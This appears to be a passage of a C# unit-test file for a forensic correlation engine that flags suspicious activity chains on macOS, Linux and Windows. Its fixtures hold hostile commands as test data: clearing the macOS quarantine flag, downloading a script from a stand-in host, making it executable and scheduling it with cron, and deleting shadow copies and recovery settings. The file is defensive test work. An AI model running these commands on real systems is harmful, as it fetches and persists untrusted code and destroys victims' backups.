    private static Fact AppUse(string app, int min = 5) => Mc("App Usage", ("app", app), ("start_utc", L(min)), ("duration_seconds", "60"));

    [Fact]
    public void Gatekeeper_a_cleared_quarantine_flag_the_download_and_the_app_opening_link_by_name()
    {
        var f = One(new[] { Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app", min: 0), Quarantine("Foo.dmg"), AppUse("Foo") }, "COR-GATEKEEPER-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "value", "value" }, Links(f));
        Assert.Equal("3 of 3 steps (1 optional)", f.Fields["completeness"]);
    }

    [Fact]
    public void Gatekeeper_the_download_step_is_optional_and_a_catalogue_entry_can_stand_for_the_opening()
    {
        var cat = Mc("Persistence (On-Disk Catalog)", ("type", "LaunchAgent"), ("scope", "user"), ("name", "com.foo.agent"), ("program", "/Users/raj/Downloads/Foo.app/Contents/MacOS/Foo"), ("source_file", "/Users/raj/Library/LaunchAgents/com.foo.agent.plist"));
        var f = One(new[] { Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app"), cat }, "COR-GATEKEEPER-01");
        Assert.Equal("2 of 3 steps (1 optional)", f.Fields["completeness"]);
    }

    [Fact]
    public void Gatekeeper_a_listing_command_another_app_or_no_opening_is_no_finding()
    {
        None(new[] { Hist("xattr -l /Users/raj/Downloads/Foo.app"), AppUse("Foo") }, "COR-GATEKEEPER-01");
        None(new[] { Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app"), AppUse("Bar") }, "COR-GATEKEEPER-01");
        None(new[] { Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app"), Quarantine("Foo.dmg") }, "COR-GATEKEEPER-01");
    }

    // ---- COR-RATSCREEN-01 -------------------------------------------------------------------------------------

    private static Fact Grant(string service, string client = "com.philandro.anydesk", string value = "Allowed") =>
        Mc("Privacy Grants (TCC)", ("service", service), ("client", client), ("auth_value", value), ("last_modified_utc", T(1)));

    [Fact]
    public void A_remote_control_app_allowed_to_record_the_screen_links_to_its_download_and_a_refusal_or_another_app_does_not()
    {
        var dl = Mod("crossplatform.browser", "Downloads", ("target_path", "/Users/raj/Downloads/anydesk.dmg"), ("start_utc", T(0)), ("source_url", "https://anydesk.com/x"));
        var f = One(new[] { dl, Grant("kTCCServiceScreenCapture"), Grant("kTCCServiceAccessibility", value: "Denied") }, "COR-RATSCREEN-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal("2 of 4 steps (3 optional)", f.Fields["completeness"]);
        Assert.Equal(Severity.Medium, One(new[] { Grant("kTCCServiceScreenCapture") }, "COR-RATSCREEN-01").Severity);
        None(new[] { dl, Grant("kTCCServiceScreenCapture", value: "Denied"), Grant("kTCCServiceScreenCapture", "us.zoom.xos") }, "COR-RATSCREEN-01");
    }

    // ---- COR-SEARCHINST-01 and COR-APPGONE-01 -----------------------------------------------------------------

    private static Fact Pkg(string app, int min) => Mc("Application Installs and Removals", ("application", app), ("action", "Installed"), ("time_created_utc", T(min)));

    [Fact]
    public void A_searched_tool_installed_the_same_day_links_and_a_later_install_or_an_ordinary_app_does_not()
    {
        static Fact Search(string term) => Mod("crossplatform.browser", "Search Terms", ("term", term), ("searched_at_utc", T(0)));
        Assert.Equal(Severity.Medium, One(new[] { Search("download veracrypt mac"), Pkg("VeraCrypt 1.26.30", 9) }, "COR-SEARCHINST-01").Severity);
        None(new[] { Search("veracrypt"), Pkg("VeraCrypt 1.26.30", 1500) }, "COR-SEARCHINST-01");
        None(new[] { Search("zoom"), Pkg("Zoom 6.1", 9) }, "COR-SEARCHINST-01");
    }

    [Fact]
    public void A_downloaded_installed_app_no_longer_found_links_only_with_all_three_records()
    {
        var gone = Mc("Removed Applications", ("application", "com.visicom.ManyCam.application"), ("package_id", "com.visicom.ManyCam.application"), ("action", "No longer found"), ("last_used_utc", T(60)));
        Assert.Equal(Severity.Low, One(new[] { Quarantine("ManyCam.dmg"), Pkg("ManyCam 7.10.1.3", 2), gone }, "COR-APPGONE-01").Severity);
        None(new[] { Quarantine("ManyCam.dmg"), Pkg("ManyCam 7.10.1.3", 2) }, "COR-APPGONE-01");
        None(new[] { Pkg("ManyCam 7.10.1.3", 2), gone }, "COR-APPGONE-01");
    }

    // ---- COR-WALLET-01 ----------------------------------------------------------------------------------------

    [Fact]
    public void Wallet_a_wallet_file_holding_a_seed_phrase_inside_the_program_folder()
    {
        var facts = new[]
        {
            Fp("Crypto Wallet Files", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus")),
            Fp("Wallet Contents", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus"), ("has_seed_phrase", "True")),
        };
        var f = One(facts, "COR-WALLET-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "record" }, Links(f));
        Assert.Contains("raj", f.Fields["accounts"]);
        One(new[] { Fp("Crypto Wallet Apps", "/Users/raj/Library/Application Support/Ledger Live", ("app", "Ledger Live")), Fp("Wallet Contents", "/Users/raj/Library/Application Support/Ledger Live/w.json", ("app", "Ledger Live"), ("xpub_count", "2")) }, "COR-WALLET-01");
    }

    [Fact]
    public void Wallet_an_installed_wallet_with_no_key_material_or_one_in_another_folder_is_no_finding()
    {
        None(new[] { Fp("Crypto Wallet Files", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus")), Fp("Wallet Contents", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus"), ("has_seed_phrase", "False"), ("xpub_count", "0")) }, "COR-WALLET-01");
        None(new[] { Fp("Crypto Wallet Files", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus")), Fp("Wallet Contents", "/home/raj/.electrum/wallets/w", ("app", "Electrum"), ("has_seed_phrase", "True")) }, "COR-WALLET-01");
        None(new[] { Fp("Crypto Wallet Files", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus")) }, "COR-WALLET-01");
    }

    [Fact]
    public void Wallet_a_watchlist_hit_on_the_address_the_wallet_lists_makes_it_high()
    {
        const string addr = "0x742d35cc6634c0532925a3b844bc454e4438f44e";
        var facts = new[]
        {
            Fp("Crypto Wallet Files", "/home/raj/.ethereum/keystore", ("app", "Ethereum Keystore")),
            Fp("Wallet Contents", "/home/raj/.ethereum/keystore/UTC--1", ("app", "Ethereum Keystore"), ("has_seed_phrase", "True"), ("address", addr)),
            Finding("analyzers.keywordhash", "Crypto Address Watchlist Hit", Severity.High, ("sourceSubArtifact", "Wallet Contents"), ("address", addr.ToUpperInvariant().Replace("0X", "0x"))),
        };
        var f = One(facts, "COR-WALLET-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal("3 of 4 steps (2 optional)", f.Fields["completeness"]);
    }

    // ---- COR-DOCPROG-01 ---------------------------------------------------------------------------------------

    private static Fact Proc(string time, string parent, string child, string sid = Raj) =>
        Evt("Process Execution", "4688", time, ("data_ParentProcessName", parent), ("data_NewProcessName", child), ("data_SubjectUserSid", sid), ("data_CommandLine", child));

    [Fact]
    public void Docprog_an_office_program_that_started_a_command_interpreter()
    {
        var f = One(new[] { Proc(T(0), @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Windows\System32\cmd.exe") }, "COR-DOCPROG-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("1 of 1 steps", f.Fields["completeness"]);
        One(new[] { Proc(T(0), @"C:\Program Files\Adobe\Acrobat\AcroRd32.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe") }, "COR-DOCPROG-01");
    }

    [Fact]
    public void Docprog_a_helper_of_the_same_program_or_a_non_document_parent_is_no_finding()
    {
        None(new[] { Proc(T(0), @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Program Files\Microsoft Office\root\Office16\officeclicktorun.exe") }, "COR-DOCPROG-01");
        None(new[] { Proc(T(0), @"C:\Windows\explorer.exe", @"C:\Windows\System32\cmd.exe") }, "COR-DOCPROG-01");
    }

    [Fact]
    public void Docprog_a_live_macos_process_whose_parent_is_a_document_program()
    {
        var child = Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "812"), ("ppid", "700"), ("image", "/bin/bash"), ("cmdline", "bash -c x"), ("parent_process", "Microsoft Word (700) (pid 700)"));
        One(new[] { child }, "COR-DOCPROG-01");
        None(new[] { Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "813"), ("ppid", "1"), ("image", "/bin/bash"), ("cmdline", "bash"), ("parent_process", "launchd (1) (pid 1)")) }, "COR-DOCPROG-01");
        None(new[] { Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "814"), ("ppid", "700"), ("image", "/usr/bin/true"), ("cmdline", "true"), ("parent_process", "Microsoft Word (700) (pid 700)")) }, "COR-DOCPROG-01");
    }

    [Fact]
    public void Docprog_a_document_spawned_snapshot_row_still_owns_a_c2_connection()
    {
        var snap = Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "812"), ("ppid", "700"), ("image", "/Users/raj/Downloads/x/bash"), ("cmdline", "bash"), ("parent_process", "Microsoft Word (700) (pid 700)"));
        var c2 = Finding("analyzers.liveioc", "C2 Endpoint Match", Severity.CriticalIoc, ("remote_address", "203.0.113.50:443"), ("pid", "812"), ("established", "true"), ("state", "ESTABLISHED"), ("owner_command", "/Users/raj/Downloads/x/bash"));
        var dl = Mod("crossplatform.browser", "Downloads", ("target_path", "/Users/raj/Downloads/x/bash"), ("start_utc", T(-5)), ("source_url", "https://example.test/f"));
        Assert.Single(Findings(Run(new[] { snap, c2, dl }), "COR-C2ORIGIN-01"));
    }

    // ---- COR-VSSDEL-01 ----------------------------------------------------------------------------------------

    [Fact]
    public void Vssdel_a_shadow_copy_deletion_command_is_a_medium_finding_and_a_log_clear_by_the_same_account_joins_it()
    {
        var del = Proc(T(0), @"C:\Windows\explorer.exe", @"C:\Windows\System32\vssadmin.exe");
        del = Evt("Process Execution", "4688", T(0), ("data_NewProcessName", @"C:\Windows\System32\vssadmin.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", "vssadmin.exe delete shadows /all /quiet"));
        var f = One(new[] { del }, "COR-VSSDEL-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("1 of 2 steps (1 optional)", f.Fields["completeness"]);
        var clear = Evt("Log Tampering", "1102", T(20), ("data_SubjectUserSid", Raj), ("data_Channel", "Security"));
        var both = One(new[] { del, clear }, "COR-VSSDEL-01");
        Assert.Equal("2 of 2 steps (1 optional)", both.Fields["completeness"]);
        Assert.Equal(new[] { "sidebyside" }, Links(both));
        var other = Evt("Log Tampering", "1102", T(20), ("data_SubjectUserSid", Bob), ("data_Channel", "Security"));
        Assert.Equal("1 of 2 steps (1 optional)", One(new[] { del, other }, "COR-VSSDEL-01").Fields["completeness"]);
    }

    [Theory]
    [InlineData("wbadmin delete catalog -quiet")]
    [InlineData("bcdedit /set {default} recoveryenabled No")]
    [InlineData("wmic shadowcopy delete")]
    public void Vssdel_the_other_recovery_deletion_commands_match(string cmd)
    {
        One(new[] { Evt("Process Execution", "4688", T(0), ("data_NewProcessName", @"C:\Windows\System32\cmd.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", cmd)) }, "COR-VSSDEL-01");
    }

    [Fact]
    public void Vssdel_a_listing_command_or_a_script_block_without_the_pattern_is_no_finding()
    {
        None(new[] { Evt("Process Execution", "4688", T(0), ("data_NewProcessName", @"C:\Windows\System32\vssadmin.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", "vssadmin list shadows")) }, "COR-VSSDEL-01");
        One(new[] { Evt("Process Execution", "4104", T(0), ("script_text", "vssadmin delete shadows /all")) }, "COR-VSSDEL-01");
    }

    // ---- COR-ACCTREVIVE-01 ------------------------------------------------------------------------------------

    private static Fact Enabled(int min, string target = Bob, string by = Raj) => Evt("Account Changes", "4722", T(min), ("data_TargetSid", target), ("data_TargetUserName", "bob"), ("data_SubjectUserSid", by));
    private static Fact SignIn(int min, string sid = Bob) => Evt("Logon Events", "4624", T(min), ("data_TargetUserSid", sid), ("data_TargetUserName", "bob"), ("data_LogonType", "2"));

    [Fact]
    public void Acctrevive_an_account_enabled_by_another_person_then_signed_in_is_high_on_the_sid()
    {
        var f = One(new[] { Enabled(0), SignIn(30) }, "COR-ACCTREVIVE-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal(new[] { "identity" }, Links(f));
        Assert.Empty(Findings(Run(new[] { Enabled(0), SignIn(-30) }), "COR-ACCTREVIVE-01"));   // the sign-in came first
    }

    [Fact]
    public void Acctrevive_a_creation_enable_a_service_enabler_or_another_sid_is_no_finding()
    {
        var created = Evt("Account Changes", "4720", T(-1), ("data_TargetSid", Bob), ("data_TargetUserName", "bob"), ("data_SubjectUserSid", Raj));
        None(new[] { created, Enabled(0), SignIn(30) }, "COR-ACCTREVIVE-01");   // Windows logs 4722 right after 4720
        None(new[] { Enabled(0, by: "S-1-5-18"), SignIn(30) }, "COR-ACCTREVIVE-01");
        None(new[] { Enabled(0), SignIn(30, sid: Dom + "-1003") }, "COR-ACCTREVIVE-01");
        None(new[] { Enabled(0, by: Bob), SignIn(30) }, "COR-ACCTREVIVE-01");   // enabling oneself
        One(new[] { Evt("Account Changes", "4720", T(-600), ("data_TargetSid", Bob), ("data_TargetUserName", "bob"), ("data_SubjectUserSid", Raj)), Enabled(0), SignIn(30) }, "COR-ACCTREVIVE-01");   // created long before: a revival
    }

    // ---- COR-EXPLICITCRED-01 ----------------------------------------------------------------------------------

    private static Fact Explicit(int min, string domain = "PC", string by = Raj) => Evt("Logon Events", "4648", T(min), ("data_SubjectUserSid", by), ("data_TargetUserName", "bob"), ("data_TargetDomainName", domain));
    private static Fact ProcBy(int min, string name = "bob", string sid = Bob) =>
        Evt("Process Execution", "4688", T(min), ("data_NewProcessName", @"C:\Users\bob\Downloads\tool.exe"), ("data_SubjectUserSid", sid), ("data_SubjectUserName", name), ("data_CommandLine", "tool.exe"));

    [Fact]
    public void Explicitcred_explicit_credentials_then_a_program_started_by_the_target_account()
    {
        var f = One(new[] { Explicit(0), ProcBy(5) }, "COR-EXPLICITCRED-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "value" }, Links(f));
        Assert.Equal("User", Steps(f)[1].GetProperty("join_key").GetString());
    }

    [Fact]
    public void Explicitcred_a_local_loopback_a_late_program_the_same_account_or_a_service_subject_is_no_finding()
    {
        None(new[] { Explicit(0, domain: ""), ProcBy(5) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0, domain: "-"), ProcBy(5) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0), ProcBy(20) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0), ProcBy(-5) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0, by: Bob), ProcBy(5) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0, by: "S-1-5-18"), ProcBy(5) }, "COR-EXPLICITCRED-01");
        None(new[] { Explicit(0), ProcBy(5, name: "carol", sid: Dom + "-1003") }, "COR-EXPLICITCRED-01");
    }

    // ---- projections ------------------------------------------------------------------------------------------

    [Fact]
    public void Linux_and_macos_acts_enter_the_activity_heatmap_under_their_actor()
    {
        var facts = new List<Fact>
        {
            SshIn(0), Sudo(1), Hist("ls", min: 2),
            Lx("Recent Files (XBEL)", ("href", "file:///home/raj/a.png"), ("visited_utc", L(3)), ("source_file", "/home/raj/.local/share/recently-used.xbel")),
            Lx("Audit Log (auditd)", ("event_type", "login"), ("user_account", "raj"), ("timestamp_utc", L(4)), ("outcome", "Success"), ("remote_addr", "198.51.100.7")),
            Mc("App Usage", ("app", "Safari"), ("start_utc", L(5))),
            Mc("Unified Logs", ("event", "Sudo Command"), ("event_time", L(6)), ("user_account", "raj"), ("command", "/bin/ls")),
            Lx("System Journal (journald)", ("event_type", "cron_run_summary"), ("account", "raj"), ("command", "/tmp/a"), ("first_run_utc", L(7)), ("run_count", "3")),
        };
        var all = Run(facts);
        Assert.Equal("8", Coverage(all).Fields["dated_acts_counted"]);
        Assert.Contains(Activity(all), a => a.Fields["account"] == "raj" && a.Fields["total_acts"] == "7");
    }

    [Fact]
    public void Ambient_journal_and_audit_rows_project_nothing()
    {
        var facts = new[]
        {
            Lx("System Journal (journald)", ("realtime_utc", L(0)), ("message", "kernel noise"), ("uid", "0")),
            Lx("Audit Log (auditd)", ("event_type", "AVC"), ("timestamp_utc", L(1)), ("user_account", "raj")),
            Lx("Auth / Logons (journald)", ("event_type", "session_closed"), ("user", "root"), ("timestamp_utc", L(2))),
        };
        Assert.Equal("0", Coverage(Run(facts)).Fields["dated_acts_counted"]);
    }

    [Fact]
    public void A_macos_download_is_attributed_to_no_account_because_an_app_is_not_a_person()
    {
        var all = Run(new[] { Quarantine("Foo.dmg") });
        Assert.DoesNotContain(Activity(all), a => a.Fields["account"] == "Safari");
    }

    [Fact]
    public void A_reduced_recent_items_row_names_no_path()
    {
        var reduced = Mc("Recent Items (MRU)", ("list", "Documents"), ("path", "a | b"), ("fidelity", "REDUCED - no bookmark blob in this list decoded"), ("source_file", "/Users/raj/x.sfl2"));
        var good = Mc("Recent Items (MRU)", ("list", "Documents"), ("path", "/Users/raj/Documents/plans.docx"), ("fidelity", "Path decoded from the entry's own Apple bookmark blob - exact."), ("source_file", "/Users/raj/x.sfl2"));
        var flag = Flag("/Users/raj/Documents/plans.docx");
        var f = One(new[] { reduced, good, flag }, "COR-FLAGOPEN-01");
        Assert.Equal("Recent Items (MRU)", Steps(f)[1].GetProperty("sub_artifact").GetString());
    }

    [Fact]
    public void A_container_run_is_an_execution_and_a_tor_named_container_carries_the_family()
    {
        var c = Mod("linux.containers", "Podman Container", ("container_id", "ab"), ("names", "tor"), ("image", "ff"), ("started_at", L(0)), ("running", "True"), ("process_args", "tor -f /etc/torrc"), ("rootless", "True"), ("storage_root", "/home/raj/.local/share/containers/storage"));
        var all = Run(new[] { c });
        Assert.Equal("1", Coverage(all).Fields["dated_acts_counted"]);
        Assert.Contains(Findings(all, "COR-UNLINKED-01"), f => f.Fields["steps"]!.Contains("anonymity"));
    }

    // ---- standing properties ----------------------------------------------------------------------------------

    private static List<Fact> Everything() => new List<Fact>
    {
        Xdg("/tmp/.systemd-helper 86400"), Sudo(5), Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh"), Hist("chmod +x /tmp/p.sh"), Cron("*/5 * * * * /tmp/p.sh"),
        AuthKey(FpA), SshIn(10, fp: FpA), Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Downloads/torrents/x.iso"),
        CloudRoot("/home/raj/Dropbox"), Fp("Archive Contents", "/home/raj/Dropbox/pack.zip"), Flag("/home/raj/Dropbox/a.txt"), Missing("Default"), Recovered("Default"),
        Hist("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app", min: 0), Quarantine("Foo.dmg"), AppUse("Foo"),
        Fp("Crypto Wallet Files", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus")), Fp("Wallet Contents", "/home/raj/.config/Exodus/exodus.wallet", ("app", "Exodus"), ("has_seed_phrase", "True")),
        Proc(T(0), @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"C:\Windows\System32\cmd.exe"),
        Evt("Process Execution", "4688", T(0), ("data_NewProcessName", @"C:\Windows\System32\vssadmin.exe"), ("data_SubjectUserSid", Raj), ("data_CommandLine", "vssadmin delete shadows /all")),
        Enabled(0), SignIn(30), Explicit(0), ProcBy(5),
    };

    [Fact]
    public void Every_w2_playbook_fires_on_the_combined_scenario_and_the_output_is_deterministic_under_shuffling()
    {
        var baseline = Dump(Run(Everything()));
        var ids = Findings(Run(Everything())).Select(f => f.Fields["rule_id"]!).ToHashSet();
        var seen = string.Join(",", ids.OrderBy(x => x));
        foreach (var id in new[] { "COR-ROOTCRON-01", "COR-SHELLDLRUN-01", "COR-SSHKEY-01", "COR-P2PSHARE-01", "COR-CLOUDHIT-01", "COR-ARCHIVESTAGE-01", "COR-BROWSERWIPE-01",
                     "COR-GATEKEEPER-01", "COR-WALLET-01", "COR-DOCPROG-01", "COR-VSSDEL-01", "COR-ACCTREVIVE-01", "COR-EXPLICITCRED-01" })
            Assert.True(ids.Contains(id), $"{id} missing; saw {seen}");
        for (var seed = 1; seed <= 3; seed++) Assert.Equal(baseline, Dump(Run(Shuffled(Everything(), seed))));
    }

    [Fact]
    public void With_playbooks_off_every_cited_signal_still_surfaces_as_a_chain_or_an_unlinked_signal()
    {
        var all = Run(Everything(), new FootprintLog(), "/nonexistent-sidecar", playbooksOff: true);
        Assert.DoesNotContain(Findings(all), f => f.Fields["rule_id"]!.StartsWith("COR-") && f.Fields["rule_id"] is not ("COR-CHAIN-01" or "COR-SIGNALS-01" or "COR-UNLINKED-01"));
        Assert.Contains(Findings(all), f => f.Fields["rule_id"] == "COR-UNLINKED-01");
    }

    [Fact]
    public void A_noise_stamped_anchor_never_starts_a_w2_playbook()
    {
        var flag = Stamp(Flag("/home/raj/Downloads/torrents/x.iso"));
        None(new[] { Torrent("/home/raj/Downloads/torrents"), flag }, "COR-P2PSHARE-01");
        None(new[] { Stamp(Xdg("/tmp/.h")), Sudo(5) }, "COR-ROOTCRON-01");
    }
}
